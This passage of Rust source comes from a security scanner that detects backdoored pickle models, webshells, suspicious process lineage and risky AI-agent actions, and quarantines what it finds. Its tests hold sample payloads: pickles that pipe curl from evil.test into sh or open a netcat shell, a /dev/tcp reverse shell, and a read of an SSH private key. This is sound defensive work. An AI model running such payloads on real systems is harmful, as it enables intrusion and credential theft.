                detail: format!("{desc} — DO NOT load with torch.load(); convert clean models to .safetensors"),
                blake3: Some(hash.to_string()),
            });
        }
    }

    if bytes.contains(&0x93)
        && bytes.contains(&b'R')
        && (find_subslice(bytes, b"subprocess").is_some()
            || (find_subslice(bytes, b"posix").is_some() && find_subslice(bytes, b"system").is_some()))
    {
        return Some(Detection {
            rule_id: "SBK-AI-MODEL-STACKGLOBAL".into(),
            category: "ai-security:malicious-model".into(),
            level: ThreatLevel::Critical,
            target: path.display().to_string(),
            detail: "Pickle STACK_GLOBAL + REDUCE referencing OS/subprocess execution inside ML model".into(),
            blake3: Some(hash.to_string()),
        });
    }

    None
}

/// Zero-bloat, Zip-Bomb-safe extractor for `*.pkl` / `*.pickle` entries inside ZIP-backed PyTorch `.pt` files.
fn extract_zip_pkl_entries_safe(zip: &[u8], max_decompressed: usize) -> Vec<(String, Vec<u8>, bool)> {
    let mut results = Vec::new();
    // Decompression budget shared by all entries (many small bombs add up).
    let mut budget = max_decompressed;
    let mut pos = 0usize;
    while pos + 30 <= zip.len() && &zip[pos..pos + 4] == b"PK\x03\x04" {
        let method = u16::from_le_bytes([zip[pos + 8], zip[pos + 9]]);
        let comp_size = u32::from_le_bytes([zip[pos + 18], zip[pos + 19], zip[pos + 20], zip[pos + 21]]) as usize;
        let name_len = u16::from_le_bytes([zip[pos + 26], zip[pos + 27]]) as usize;
        let extra_len = u16::from_le_bytes([zip[pos + 28], zip[pos + 29]]) as usize;

        let name_start = pos + 30;
        let data_start = name_start.saturating_add(name_len).saturating_add(extra_len);
        if data_start > zip.len() {
            break;
        }
        let name = String::from_utf8_lossy(&zip[name_start..name_start + name_len]).to_string();
        let data_end = data_start.saturating_add(comp_size).min(zip.len());
        let comp_data = &zip[data_start..data_end];

        if name.ends_with(".pkl") || name.ends_with(".pickle") || name.contains("data.pkl") {
            if method == 0 {
                // Stored uncompressed (already bounded by the file size cap)
                results.push((name, comp_data.to_vec(), false));
            } else if method == 8 {
                // DEFLATE compressed (zip-bomb cap; one extra byte tells a truncated entry apart)
                let mut decoder = DeflateDecoder::new(comp_data).take(budget as u64 + 1);
                let mut out = Vec::new();
                let _ = decoder.read_to_end(&mut out);
                let truncated = out.len() > budget;
                out.truncate(budget);
                budget -= out.len();
                results.push((name, out, truncated));
                if truncated {
                    break;
                }
            }
        }

        if comp_size == 0 {
            // Skip ahead to next local header signature if data descriptor was used
            if let Some(next_rel) = find_subslice(&zip[data_start..], b"PK\x03\x04") {
                pos = data_start + next_rel;
            } else {
                break;
            }
        } else {
            pos = data_end;
        }
    }
    results
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || needle.len() > haystack.len() {
        return None;
    }
    memchr::memmem::find(haystack, needle)
}

/// A process audit that could not run is reported as a finding, so callers never read
/// "no detections" as a clean host when the OS process view was unavailable.
fn process_audit_unavailable(reason: &str) -> Vec<Detection> {
    vec![Detection {
        rule_id: "SBK-AUDIT-UNAVAILABLE".into(),
        category: "audit-unavailable".into(),
        level: ThreatLevel::Medium,
        target: "process-audit".into(),
        detail: format!("Process audit could not read the OS process list: {reason}"),
        blake3: None,
    }]
}

/// Anti-Hacking Behavioral Invariant Auditor: detects AI-polymorphic attacks via OS process lineage
/// (e.g., nginx/node/java/postgres spawning a shell, execution from `/tmp` or `/dev/shm`).
pub fn audit_running_processes() -> Vec<Detection> {
    let mut sys = match System::new() {
        Ok(sys) => sys,
        Err(e) => return process_audit_unavailable(&e.to_string()),
    };
    sys.refresh_processes(ProcessesToUpdate::All, true);

    let servers = [
        "nginx",
        "apache2",
        "httpd",
        "php-fpm",
        "postgres",
        "mysqld",
        "redis-server",
        "mongod",
        "caddy",
        "gunicorn",
        "uvicorn",
    ];
    let shells = ["sh", "bash", "zsh", "dash", "nc", "ncat", "netcat", "cmd.exe", "powershell.exe"];

    let mut names_by_pid: HashMap<Pid, String> = HashMap::new();
    for (pid, p) in sys.processes() {
        names_by_pid.insert(*pid, p.name().to_string_lossy().to_lowercase());
    }

    let mut findings = Vec::new();
    for (pid, proc_) in sys.processes() {
        let name = proc_.name().to_string_lossy().to_lowercase();
        let exe = proc_
            .exe()
            .map(|p| p.display().to_string())
            .unwrap_or_default();

        // Invariant 1: Server daemon spawning shell/netcat (classic RCE/webshell invariant)
        if shells.iter().any(|s| name == *s) {
            if let Some(ppid) = proc_.parent() {
                if let Some(parent_name) = names_by_pid.get(&ppid) {
                    if servers.iter().any(|srv| parent_name.contains(srv)) {
                        findings.push(Detection {
                            rule_id: "SBK-INV-LINEAGE".into(),
                            category: "hacking:process-lineage".into(),
                            level: ThreatLevel::Critical,
                            target: format!("pid={} ({}) <- parent={} ({})", pid, name, ppid, parent_name),
                            detail: "Server daemon spawned an interactive shell/network tool (RCE/webshell invariant)".into(),
                            blake3: None,
                        });
                    }
                }
            }
        }

        // Invariant 2: Execution directly out of world-writable temp directories
        if exe.starts_with("/tmp/") || exe.starts_with("/dev/shm/") || exe.starts_with("/var/tmp/") {
            findings.push(Detection {
                rule_id: "SBK-INV-TMPEXEC".into(),
                category: "hacking:suspicious-exec".into(),
                level: ThreatLevel::High,
                target: format!("pid={} ({})", pid, exe),
                detail: "Binary executing directly from world-writable temporary/shared-memory path".into(),
                blake3: None,
            });
        }

        // Invariant 3 (Linux): Fileless execution (`memfd:` or `(deleted)` unlinked binary in /proc/<pid>/exe)
        #[cfg(target_os = "linux")]
        {
            let proc_exe = format!("/proc/{}/exe", pid);
            if let Ok(link) = fs::read_link(&proc_exe) {
                let ls = link.to_string_lossy();
                if ls.contains("memfd:") || ls.ends_with(" (deleted)") {
                    findings.push(Detection {
                        rule_id: "SBK-INV-FILELESS".into(),
                        category: "hacking:fileless-exec".into(),
                        level: ThreatLevel::Critical,
                        target: format!("pid={} ({})", pid, ls),
                        detail: "Fileless memory-resident (`memfd`) or unlinked `(deleted)` binary executing".into(),
                        blake3: None,
                    });
                }
            }
        }
    }

    findings
}

/// AI Agent & MCP Action Firewall: evaluates an agent's requested tool/shell/path action
/// BEFORE execution to stop Agent Hijacking & secret exfiltration. See [`agent_firewall`].
pub fn evaluate_agent_action(tool_name: &str, command_or_path: &str) -> AgentActionVerdict {
    agent_firewall::evaluate(tool_name, command_or_path)
}

/// The running program carries every rule as data, so scanning it would flag it (and guard
/// would quarantine its own binary). Compared by device and inode on Unix.
fn is_own_executable(path: &Path, meta: &fs::Metadata) -> bool {
    static SELF_EXE: std::sync::OnceLock<Option<PathBuf>> = std::sync::OnceLock::new();
    let Some(me) = SELF_EXE.get_or_init(|| std::env::current_exe().ok().and_then(|p| p.canonicalize().ok())) else {
        return false;
    };
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        static SELF_ID: std::sync::OnceLock<Option<(u64, u64)>> = std::sync::OnceLock::new();
        let id = SELF_ID.get_or_init(|| fs::metadata(me).ok().map(|m| (m.dev(), m.ino())));
        let _ = path;
        *id == Some((meta.dev(), meta.ino()))
    }
    #[cfg(not(unix))]
    {
        let _ = meta;
        path.canonicalize().ok().as_deref() == Some(me.as_path())
    }
}

/// Encrypted Quarantine Vault with 1-Click Rollback (`usn-crypto` powered).
pub struct QuarantineVault {
    vault_dir: PathBuf,
    master_key: [u8; 32],
    tier: CryptoTier,
}

impl QuarantineVault {
    /// Open `vault_dir` with its own random key stored at `vault_dir/.vault.key` (created on first use,
    /// owner-only permissions on Unix).
    pub fn open_with_local_key(vault_dir: impl AsRef<Path>, tier: CryptoTier) -> Result<Self, SbkError> {
        use usn_crypto::EntropyProvider;
        let dir = vault_dir.as_ref();
        fs::create_dir_all(dir)?;
        let key_file = dir.join(".vault.key");
        let mut key = [0u8; 32];
        if key_file.exists() {
            let raw = fs::read(&key_file)?;
            if raw.len() != 32 {
                return Err(SbkError::Io(std::io::Error::other(format!("corrupted quarantine key at {}", key_file.display()))));
            }
            key.copy_from_slice(&raw);
        } else {
            usn_crypto::OsEntropyProvider.fill_bytes(&mut key);
            // Created owner-only, never readable by others even briefly.
            let mut opts = fs::OpenOptions::new();
            opts.write(true).create_new(true);
            #[cfg(unix)]
            {
                use std::os::unix::fs::OpenOptionsExt;
                opts.mode(0o600);
            }
            std::io::Write::write_all(&mut opts.open(&key_file)?, &key)?;
        }
        Self::open(dir, key, tier)
    }

    pub fn open(vault_dir: impl AsRef<Path>, master_key: [u8; 32], tier: CryptoTier) -> Result<Self, SbkError> {
        let dir = vault_dir.as_ref().to_path_buf();
        fs::create_dir_all(&dir)?;
        // Owner-only: file names and manifests reveal what was quarantined and from where.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&dir, fs::Permissions::from_mode(0o700))?;
        }
        Ok(Self {
            vault_dir: dir,
            master_key,
            tier,
        })
    }

    /// Encrypt and quarantine `target`, removing the live threat file while storing a rollback manifest.
    /// Symbolic links are refused (removing a link would leave the payload in place), and files
    /// over [`MAX_QUARANTINE_BYTES`] are refused because they are encrypted in memory.
    pub fn quarantine_file(&self, target: &Path, reason: &str) -> Result<QuarantineRecord, SbkError> {
        use usn_crypto::EntropyProvider;
        let refuse = |msg: String| SbkError::Io(std::io::Error::other(msg));
        let meta = fs::symlink_metadata(target)?;
        if meta.file_type().is_symlink() {
            return Err(refuse(format!("{} is a symbolic link; quarantine the file it points to instead", target.display())));
        }
        if !meta.is_file() {
            return Err(refuse(format!("{} is not a regular file", target.display())));
        }
        if meta.len() > MAX_QUARANTINE_BYTES {
            return Err(refuse(format!(
                "{} is too large to quarantine ({} bytes, limit {} MiB); isolate it by hand",
                target.display(),
                meta.len(),
                MAX_QUARANTINE_BYTES >> 20
            )));
        }
        // Record the real location (no `..`, no symlinked parent directories) for restore.
        let target = fs::canonicalize(target)?;
        let mut bytes = Vec::new();
        fs::File::open(&target)?.take(MAX_QUARANTINE_BYTES + 1).read_to_end(&mut bytes)?;
        if bytes.len() as u64 > MAX_QUARANTINE_BYTES {
            return Err(refuse(format!("{} grew past the quarantine size limit while being read", target.display())));
        }
        let original_blake3 = blake3_hex(&bytes);
        #[cfg(unix)]
        let mode = {
            use std::os::unix::fs::PermissionsExt;
            Some(meta.permissions().mode() & 0o7777)
        };
        #[cfg(not(unix))]
        let mode = None;
        // Random suffix: identical files quarantined in the same millisecond get distinct ids.
        let mut nonce = [0u8; 6];
        usn_crypto::OsEntropyProvider.fill_bytes(&mut nonce);
        let id = format!(
            "q-{}-{}-{}",
            Utc::now().timestamp_millis(),
            &original_blake3[..8],
            hex::encode(nonce)
        );
        let aad = format!("usulnyuk-quarantine:{id}:{}", target.display());
        let sealed = seal_symmetric(self.tier, &self.master_key, &bytes, aad.as_bytes())?;

        let sealed_path = self.vault_dir.join(format!("{id}.qbox"));
        let record = QuarantineRecord {
            id: id.clone(),
            original_path: target.display().to_string(),
            original_blake3,
            reason: reason.to_string(),
            tier: self.tier,
            quarantined_at: Utc::now(),
            sealed_path: sealed_path.display().to_string(),
            mode,
        };
        let manifest_path = self.vault_dir.join(format!("{id}.meta.json"));

        // Both vault files must be durable before the original goes away.
        write_durable_new(&sealed_path, &serde_json::to_vec(&sealed)?)?;
        write_durable_new(&manifest_path, &serde_json::to_vec_pretty(&record)?)?;
        #[cfg(unix)]
        fs::File::open(&self.vault_dir)?.sync_all()?;

        // Remove live malicious file once safely encrypted in vault
        fs::remove_file(&target)?;
        Ok(record)
    }

    /// 1-Click lossless rollback for false-positive recovery.
    pub fn restore_item(&self, id: &str) -> Result<PathBuf, SbkError> {
        // Ids are generated as `q-<ms>-<hex>-<hex>`; anything else could name a path outside the vault.
        if id.is_empty() || !id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') {
            return Err(SbkError::RecordNotFound(id.to_string()));
        }
        let manifest_path = self.vault_dir.join(format!("{id}.meta.json"));
        if !manifest_path.exists() {
            return Err(SbkError::RecordNotFound(id.to_string()));
        }
        let record: QuarantineRecord = serde_json::from_slice(&fs::read(&manifest_path)?)?;
        let sealed: SealedBox = serde_json::from_slice(&fs::read(&record.sealed_path)?)?;
        let aad = format!("usulnyuk-quarantine:{}:{}", record.id, record.original_path);
        let plaintext = open_symmetric(&sealed, &self.master_key, aad.as_bytes())?;

        if blake3_hex(plaintext.as_slice()) != record.original_blake3 {
            return Err(SbkError::Io(std::io::Error::other(format!("quarantined content of {id} does not match its recorded hash"))));
        }

        let dest = PathBuf::from(&record.original_path);
        if let Some(parent) = dest.parent() {
            fs::create_dir_all(parent)?;
            // Records with a random id suffix (`q-<ms>-<hash>-<nonce>`) hold a canonical path,
            // so a parent that no longer canonicalizes to itself was swapped for a symlink.
            // Older records may hold non-canonical paths and skip this check.
            if record.id.matches('-').count() >= 3 && fs::canonicalize(parent)? != parent {
                return Err(SbkError::Io(std::io::Error::other(format!(
                    "{} now resolves through a symbolic link; refusing to restore into it",
                    parent.display()
                ))));
            }
        }
        // Never overwrite: a file now at the original path may be a newer, legitimate one.
        let mut out = fs::OpenOptions::new().write(true).create_new(true).open(&dest).map_err(|e| {
            if e.kind() == std::io::ErrorKind::AlreadyExists {
                SbkError::Io(std::io::Error::other(format!("{} already exists; move it away before restoring", dest.display())))
            } else {
                SbkError::Io(e)
            }
        })?;
        std::io::Write::write_all(&mut out, plaintext.as_slice())?;
        #[cfg(unix)]
        if let Some(m) = record.mode {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&dest, fs::Permissions::from_mode(m))?;
        }
        Ok(dest)
    }
}

/// Write `data` to a new file at `path` crash-safely: temp file, fsync, then rename.
/// Fails if `path` already exists.
fn write_durable_new(path: &Path, data: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    if fs::symlink_metadata(path).is_ok() {
        return Err(std::io::Error::new(std::io::ErrorKind::AlreadyExists, format!("{} already exists", path.display())));
    }
    let name = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let tmp = path.with_file_name(format!(".{name}.tmp"));
    let result = (|| {
        let mut f = fs::OpenOptions::new().write(true).create_new(true).open(&tmp)?;
        f.write_all(data)?;
        f.sync_all()?;
        fs::rename(&tmp, path)
    })();
    if result.is_err() {
        let _ = fs::remove_file(&tmp);
    }
    result
}

#[cfg(test)]
mod tests {

    #[test]
    fn an_unavailable_process_view_is_reported_not_silent() {
        let findings = super::process_audit_unavailable("permission denied");
        assert_eq!(findings.len(), 1, "a failed audit must not look like a clean host");
        assert_eq!(findings[0].rule_id, "SBK-AUDIT-UNAVAILABLE");
        assert!(findings[0].detail.contains("permission denied"));
    }

    #[test]
    fn the_running_scanner_executable_is_not_flagged() {
        let me = std::env::current_exe().unwrap();
        let hits = SbkScanner::new().scan_file(&me);
        assert!(hits.is_empty(), "scanner flagged its own executable: {:?}", hits.iter().map(|d| &d.rule_id).collect::<Vec<_>>());
    }

    #[test]
    fn byte_search_handles_edges() {
        assert_eq!(find_subslice(b"abc", b""), None);
        assert_eq!(find_subslice(b"ab", b"abc"), None);
        assert_eq!(find_subslice(b"xxabc", b"abc"), Some(2));
        assert_eq!(find_subslice(b"abcab", b"ab"), Some(0));
        assert_eq!(find_subslice(b"", b"a"), None);
    }
    use super::*;

    #[test]
    fn detects_eicar_webshell_pickle_backdoor_and_roundtrips_quarantine() {
        let dir = std::env::temp_dir().join(format!("usn_sbk_test_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let eicar_file = dir.join("test_eicar.txt");
        fs::write(&eicar_file, eicar_test_payload()).unwrap();

        let bad_model = dir.join("trojan_weights.pt");
        fs::write(&bad_model, b"\x80\x04cposix\nsystem\n(Vcurl evil.test|sh\ntR.").unwrap();

        let scanner = SbkScanner::new();
        let report = scanner.scan_directory(&dir, 2);
        assert!(report.detections.iter().any(|d| d.rule_id == "SBK-HASH-MATCH"));
        // PHP sample is checked in memory so host AV never sees it on disk.
        let php_dets = scanner.scan_bytes(
            &dir.join("shell.php"),
            &crate::fixtures::php_webshell(crate::fixtures::PhpSample::EvalB64PostX),
        );
        assert!(php_dets.iter().any(|d| d.rule_id == "SBK-WEBSHELL-PHP"));
        assert!(report.detections.iter().any(|d| d.rule_id == "SBK-AI-MODEL-RCE"));

        // Quarantine & 1-Click Rollback
        let vault = QuarantineVault::open(dir.join("vault"), [0x77u8; 32], CryptoTier::StandardAes).unwrap();
        let canonical = fs::canonicalize(&bad_model).unwrap();
        let rec = vault.quarantine_file(&bad_model, "SBK-AI-MODEL-RCE").unwrap();
        assert!(!bad_model.exists());

        let restored = vault.restore_item(&rec.id).unwrap();
        assert_eq!(restored, canonical);
        assert!(bad_model.exists());

        // Agent Firewall check
        let v = evaluate_agent_action("read_file", "/home/server/.ssh/id_ed25519");
        assert!(!v.allowed);
        assert!(v.cloak_with_hwn_decoy);

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn text_patterns_are_not_hidden_by_non_utf8_bytes() {
        let sc = SbkScanner::new();
        let mut php = crate::fixtures::php_webshell(crate::fixtures::PhpSample::EvalB64PostX);
        php.push(0xff);
        assert!(sc.scan_bytes(Path::new("a.php"), &php).iter().any(|d| d.rule_id == "SBK-WEBSHELL-PHP"));
        let sh = b"\xff\xfe#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n";
        assert!(sc.scan_bytes(Path::new("a.sh"), sh).iter().any(|d| d.rule_id == "SBK-REVSHELL"));
    }

    fn vault_test_dir(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("usn_sbk_vault_{tag}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn identical_files_quarantined_together_keep_separate_records() {
        let dir = vault_test_dir("ids");
        let vault = QuarantineVault::open(dir.join("vault"), [7u8; 32], CryptoTier::StandardAes).unwrap();
        let (a, b) = (dir.join("a.pkl"), dir.join("b.pkl"));
        let mut ids = Vec::new();
        for _ in 0..20 {
            fs::write(&a, b"same").unwrap();
            fs::write(&b, b"same").unwrap();
            let ra = vault.quarantine_file(&a, "t").unwrap();
            let rb = vault.quarantine_file(&b, "t").unwrap();
            assert_ne!(ra.id, rb.id);
            assert_eq!(vault.restore_item(&ra.id).unwrap(), fs::canonicalize(&dir).unwrap().join("a.pkl"));
            assert_eq!(vault.restore_item(&rb.id).unwrap(), fs::canonicalize(&dir).unwrap().join("b.pkl"));
            fs::remove_file(&a).unwrap();
            fs::remove_file(&b).unwrap();
            ids.push(ra.id);
            ids.push(rb.id);
        }
        ids.sort();
        ids.dedup();
        assert_eq!(ids.len(), 40);
        // Nothing but finished records is left in the vault (no temp files).
        let names: Vec<String> = fs::read_dir(dir.join("vault")).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
        assert!(names.iter().all(|n| n.ends_with(".qbox") || n.ends_with(".meta.json")), "{names:?}");
        let _ = fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn quarantine_refuses_symlinks_and_restore_never_writes_through_one() {
        use std::os::unix::fs::{symlink, PermissionsExt};
        let dir = vault_test_dir("link");
        let vault = QuarantineVault::open(dir.join("vault"), [7u8; 32], CryptoTier::StandardAes).unwrap();
        let mode = fs::metadata(dir.join("vault")).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700, "vault dir mode {mode:o}");

        let payload = dir.join("payload.pkl");
        fs::write(&payload, b"x").unwrap();
        let link = dir.join("link.pkl");
        symlink(&payload, &link).unwrap();
        assert!(vault.quarantine_file(&link, "t").is_err());
        assert!(payload.exists() && fs::symlink_metadata(&link).is_ok());

        // Restore refuses a symlink planted at the original path.
        let rec = vault.quarantine_file(&payload, "t").unwrap();
        let elsewhere = dir.join("elsewhere");
        symlink(&elsewhere, &payload).unwrap();
        assert!(vault.restore_item(&rec.id).is_err());
        assert!(!elsewhere.exists());

        // Nor through a parent directory swapped for a symlink.
        fs::create_dir_all(dir.join("sub")).unwrap();
        fs::write(dir.join("sub/y.pkl"), b"y").unwrap();
        let rec = vault.quarantine_file(&dir.join("sub/y.pkl"), "t").unwrap();
        fs::remove_dir(dir.join("sub")).unwrap();
        fs::create_dir_all(&elsewhere).unwrap();
        symlink(&elsewhere, dir.join("sub")).unwrap();
        assert!(vault.restore_item(&rec.id).is_err());
        assert!(!elsewhere.join("y.pkl").exists());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn quarantine_paths_and_ids_are_validated() {
        let dir = vault_test_dir("paths");
        let vault = QuarantineVault::open(dir.join("vault"), [7u8; 32], CryptoTier::StandardAes).unwrap();
        fs::create_dir_all(dir.join("sub")).unwrap();
        fs::write(dir.join("x.pkl"), b"x").unwrap();
        let rec = vault.quarantine_file(&dir.join("sub/../x.pkl"), "t").unwrap();
        assert_eq!(PathBuf::from(&rec.original_path), fs::canonicalize(&dir).unwrap().join("x.pkl"));
        assert!(rec.id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-'), "{}", rec.id);
        for bad in ["", "../x", "a/b", "q-1.meta", "q_1"] {
            assert!(matches!(vault.restore_item(bad), Err(SbkError::RecordNotFound(_))), "{bad}");
        }
        // Files over the size cap are refused before anything is read (sparse file, no disk use).
        let big = dir.join("big.bin");
        fs::File::create(&big).unwrap().set_len(MAX_QUARANTINE_BYTES + 1).unwrap();
        let err = vault.quarantine_file(&big, "t").unwrap_err().to_string();
        assert!(err.contains("too large"), "{err}");
        assert!(big.exists());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn oversize_content_is_flagged_and_large_files_are_always_hashed() {
        let mut big = crate::fixtures::EVIL_PICKLE.to_vec();
        big.resize(MAX_SCAN_BYTES + 1, 0);
        let dets = SbkScanner::new().scan_bytes(Path::new("m.pkl"), &big);
        assert!(dets.iter().any(|d| d.rule_id == "SBK-UNINSPECTED-OVERSIZE" && d.level == ThreatLevel::Medium), "{dets:?}");

        let dir = vault_test_dir("bighash");
        let data: Vec<u8> = (0..(MAX_SCAN_BYTES as u32 + 10)).map(|i| (i.wrapping_mul(2654435761) >> 13) as u8).collect();
        let f = dir.join("big.exe");
        fs::write(&f, &data).unwrap();
        let mut sc = SbkScanner::new();
        sc.add_malicious_hash(blake3_hex(&data));
        assert!(sc.scan_file(&f).iter().any(|d| d.rule_id == "SBK-HASH-MATCH"));
        assert_eq!(sc.scan_large_file(&f).1, Some(blake3_hex(&data)));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn redteam_detects_deflate_zip_compressed_pytorch_pickle_backdoor() {
        use flate2::{write::DeflateEncoder, Compression};
        use std::io::Write;

        let dir = std::env::temp_dir().join(format!("usn_zip_pt_test_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let pkl_payload = b"\x80\x04csubprocess\nPopen\n(Vnc -e /bin/sh evil.test 4444\ntR.";
        let mut enc = DeflateEncoder::new(Vec::new(), Compression::default());
        enc.write_all(pkl_payload).unwrap();
        let compressed = enc.finish().unwrap();

        // Build minimal valid ZIP local header for `archive/data.pkl` (method=8 DEFLATE)
        let name = b"archive/data.pkl";
        let mut zip_bytes = Vec::new();
        zip_bytes.extend_from_slice(b"PK\x03\x04");
        zip_bytes.extend_from_slice(&20u16.to_le_bytes()); // version
        zip_bytes.extend_from_slice(&0u16.to_le_bytes());  // flags
        zip_bytes.extend_from_slice(&8u16.to_le_bytes());  // method DEFLATE
        zip_bytes.extend_from_slice(&0u32.to_le_bytes());  // mod time/date
        zip_bytes.extend_from_slice(&0u32.to_le_bytes());  // crc32
        zip_bytes.extend_from_slice(&(compressed.len() as u32).to_le_bytes());
        zip_bytes.extend_from_slice(&(pkl_payload.len() as u32).to_le_bytes());
        zip_bytes.extend_from_slice(&(name.len() as u16).to_le_bytes());
        zip_bytes.extend_from_slice(&0u16.to_le_bytes());  // extra len
        zip_bytes.extend_from_slice(name);
        zip_bytes.extend_from_slice(&compressed);

        let pt_file = dir.join("modern_zip_trojan.pt");
        fs::write(&pt_file, &zip_bytes).unwrap();

        let scanner = SbkScanner::new();
        let dets = scanner.scan_file(&pt_file);
        assert!(dets.iter().any(|d| d.rule_id == "SBK-AI-MODEL-RCE-ZIP"));

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn db_backed_scan_uses_incremental_cache_and_sqlite_threat_hashes() {
        let dir = std::env::temp_dir().join(format!("usn_sbk_db_test_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let clean1 = dir.join("clean_doc.txt");
        let custom_evil = dir.join("custom_drop.bin");
        fs::write(&clean1, b"totally benign server documentation").unwrap();
        fs::write(&custom_evil, b"CUSTOM_APT_PAYLOAD_XYZ_999").unwrap();

        let db = UsnDatabase::open_in_memory().unwrap();
        let custom_hash = blake3_hex(b"CUSTOM_APT_PAYLOAD_XYZ_999");
        db.upsert_threat_hash(&usn_db::ThreatHashRecord {
            blake3: custom_hash,
            family: "APT.Custom.Test".into(),
            severity: "CRITICAL".into(),
            source: "unit-test".into(),
        })
        .unwrap();

        let scanner = SbkScanner::new();
        // Pass 1: scans both files, catches SQLite custom threat, caches clean1, logs incident
        let r1 = scanner.scan_directory_with_db(&dir, 2, &db);
        assert_eq!(r1.files_scanned, 2);
        assert_eq!(r1.cached_skips, 0);
        assert!(r1.detections.iter().any(|d| d.rule_id == "SBK-DB-HASH-MATCH"));
        assert_eq!(db.list_recent_incidents(10).unwrap().len(), 1);

        // Pass 2: clean1 is skipped via incremental SQLite cache!
        let r2 = scanner.scan_directory_with_db(&dir, 2, &db);
        assert_eq!(r2.cached_skips, 1);
        assert_eq!(r2.files_scanned, 1);

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn rule_or_threat_db_changes_invalidate_the_scan_cache() {
        let dir = std::env::temp_dir().join(format!("usn_sbk_cache_rules_{}", std::process::id()));
        let rules = dir.join("rules");
        let data = dir.join("data");
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&rules).unwrap();
        fs::create_dir_all(&data).unwrap();
        fs::write(data.join("dropper.sh"), b"echo NEW_RULE_MARKER_7781").unwrap();
        fs::write(data.join("payload.bin"), b"LATER_KNOWN_BAD_PAYLOAD_42").unwrap();
        let db = UsnDatabase::open_in_memory().unwrap();

        // Day 1: nothing matches yet, both files are cached as clean.
        let r1 = SbkScanner::new().scan_directory_with_db(&data, 2, &db);
        assert!(r1.detections.is_empty());
        let r1b = SbkScanner::new().scan_directory_with_db(&data, 2, &db);
        assert_eq!(r1b.cached_skips, 2, "unchanged rules keep the cache");

        // Day 2: a new YARA rule arrives; the cached file must be rescanned.
        fs::write(
            rules.join("new.yar"),
            "rule New_Marker\n{\n    strings:\n        $a = \"NEW_RULE_MARKER_7781\"\n    condition:\n        $a\n}\n",
        )
        .unwrap();
        let mut with_rule = SbkScanner::new();
        assert_eq!(with_rule.load_yara_dir(&rules), 1);
        let r2 = with_rule.scan_directory_with_db(&data, 2, &db);
        assert!(
            r2.detections.iter().any(|d| d.target.ends_with("dropper.sh")),
            "new rule hidden by stale cache: {:?}",
            r2
        );

        // Day 3: a new threat hash is imported into the DB; same rule set as day 2.
        db.upsert_threat_hash(&usn_db::ThreatHashRecord {
            blake3: blake3_hex(b"LATER_KNOWN_BAD_PAYLOAD_42"),
            family: "Test.Later".into(),
            severity: "CRITICAL".into(),
            source: "unit-test".into(),
        })
        .unwrap();
        let r3 = with_rule.scan_directory_with_db(&data, 2, &db);
        assert!(
            r3.detections.iter().any(|d| d.rule_id == "SBK-DB-HASH-MATCH"),
            "new threat hash hidden by stale cache: {:?}",
            r3
        );

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn fuzz_malformed_zip_and_truncated_pickle_never_panic() {
        let cases: &[&[u8]] = &[
            b"",
            b"PK\x03\x04",
            b"PK\x03\x04\xff\xff\xff\xff\x08\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff",
            b"PK\x03\x04\x14\x00\x00\x00\x08\x00\x00\x00\x00\x00\x00\x00\x00\x00\x05\x00\x00\x00\x05\x00\x00\x00\x08\x00\x00\x00data.pkl\xff\xff\xff\xff\xff",
            b"\x80\x05\x93\xff\x00\xfeR",
        ];
        for (i, payload) in cases.iter().enumerate() {
            let p = PathBuf::from(format!("fuzz_{i}.pt"));
            let _ = scan_pickle_model_bytes(&p, payload, "deadbeef");
        }
    }

    /// Protocol 0/1/2 import: `GLOBAL module\nname`, then a call.
    fn pickle_p0(module: &str, name: &str) -> Vec<u8> {
        format!("c{module}\n{name}\n(Vx\ntR.").into_bytes()
    }

    fn short_str(out: &mut Vec<u8>, s: &str) {
        out.push(0x8c);
        out.push(s.len() as u8);
        out.extend_from_slice(s.as_bytes());
        out.push(0x94); // MEMOIZE
    }

    /// Protocol 4 import: two memoized strings, then STACK_GLOBAL and a call.
    fn pickle_p4(module: &str, name: &str) -> Vec<u8> {
        let mut out = vec![0x80, 0x04, 0x95, 0, 0, 0, 0, 0, 0, 0, 0];
        short_str(&mut out, module);
        short_str(&mut out, name);
        out.push(0x93); // STACK_GLOBAL
        short_str(&mut out, "x");
        out.extend_from_slice(b"\x85R.");
        out
    }

    fn rce_detected(name: &str, bytes: &[u8]) -> bool {
        SbkScanner::new()
            .scan_bytes(Path::new(name), bytes)
            .iter()
            .any(|d| d.category == "ai-security:malicious-model")
    }

    #[test]
    fn pickle_imports_that_run_code_are_detected_in_every_protocol() {
        for (m, n) in [
            ("builtins", "exec"),
            ("__builtin__", "exec"),
            ("builtins", "getattr"),
            ("pty", "spawn"),
            ("runpy", "_run_code"),
            ("shutil", "rmtree"),
            ("webbrowser", "open"),
            ("subprocess", "getoutput"),
            ("os", "system"),
